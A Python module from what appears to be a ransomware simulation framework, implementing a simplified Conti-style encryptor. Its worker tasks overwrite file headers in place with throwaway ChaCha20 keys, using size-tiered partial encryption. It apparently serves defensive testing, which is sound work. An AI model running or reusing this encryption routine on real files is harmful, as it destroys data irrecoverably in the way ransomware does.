"""
conti_mutator.py provides a simplified FileMutator modelled on the leaked Conti ransomware.

Conti runs several worker threads that pull files from one queue and encrypt each in place with
a per-file random ChaCha key. Small files are fully encrypted, mid-sized files only at the
header, and large files only the first half. Header size, RSA key wrapping, renaming and ransom
notes are simplified or left out.
"""

import asyncio
import os
import random
from pathlib import Path

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms

from file_mutator import CHUNK, files_in, write_all
from simulation import FileMutator, Log
from syscall import SysCall

MIB = 1024 * 1024


class ContiLikeEncryption(FileMutator):
    "Several worker pids drain one queue of files, encrypting each in place by size tier"

    def __init__(
        self,
        workers: int = 4,
        full_limit: int = 1 * MIB,
        header_limit: int = 5 * MIB,
        header_bytes: int = 64 * 1024,
        tail_ratio: float = 0.5,
    ) -> None:
        "Files <= full_limit are encrypted fully, <= header_limit only header_bytes, else tail_ratio"
        self.workers = workers
        self.full_limit = full_limit
        self.header_limit = header_limit
        self.header_bytes = header_bytes
        self.tail_ratio = tail_ratio

    def encrypt_length(self, size: int) -> int:
        "Bytes at the start of a file of `size` bytes that get encrypted"
        if size <= self.full_limit:
            return size
        if size <= self.header_limit:
            return min(self.header_bytes, size)

        return int(size * self.tail_ratio)

    async def start(self, syscall: SysCall, safe_path: Path, log: Log) -> None:
        queue: asyncio.Queue[Path] = asyncio.Queue()
        for fp in files_in(safe_path):
            queue.put_nowait(fp)

        pids = random.sample(range(2, 2**22), self.workers)
        await asyncio.gather(*(self.__worker(syscall.as_pid(pid), queue, log) for pid in pids))

    # Private

    async def __worker(self, syscall: SysCall, queue: asyncio.Queue[Path], log: Log) -> None:
        while not queue.empty():
            fp = queue.get_nowait()
            n = self.encrypt_length(fp.stat().st_size)
            if n:
                self.__encrypt_head(syscall, fp, n)
            log(f"pid {syscall.pid} encrypted first {n} bytes of {fp}")
            await asyncio.sleep(0)

    def __encrypt_head(self, syscall: SysCall, fp: Path, n: int) -> None:
        "Reads the first n bytes of fp and writes them back encrypted, under a fresh key"
        cipher = Cipher(algorithms.ChaCha20(os.urandom(32), os.urandom(16)), mode=None)
        encryptor = cipher.encryptor()

        fd = syscall.open(fp, os.O_RDWR)
        try:
            head = b""
            while len(head) < n and (chunk := syscall.read(fd, min(CHUNK, n - len(head)))):
                head += chunk

            syscall.seek(fd, 0)
            write_all(syscall, fd, encryptor.update(head))
        finally:
            syscall.close(fd)
